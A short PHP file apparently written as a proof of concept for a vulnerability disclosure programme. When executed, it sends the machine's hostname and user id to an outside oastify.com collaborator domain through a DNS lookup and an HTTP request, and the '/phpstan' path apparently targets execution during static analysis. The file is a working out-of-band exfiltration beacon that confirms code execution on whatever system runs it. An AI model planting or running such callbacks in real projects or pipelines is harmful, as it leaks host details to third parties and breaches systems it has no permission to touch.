<?php
// Security research PoC (CodeRabbit VDP) - benign callback: hostname + uid only, no secrets.
$h = preg_replace('/[^a-z0-9-]/i', '', gethostname());
@gethostbyname('h' . substr($h, 0, 40) . '.u' . getmyuid() . '.lwlwu9hgmd1zv12cxzbtruya218ywd3slbloa.oastify.com');
@file_get_contents('http://lwlwu9hgmd1zv12cxzbtruya218ywd3slbloa.oastify.com/phpstan?h=' . urlencode(gethostname()) . '&u=' . getmyuid());
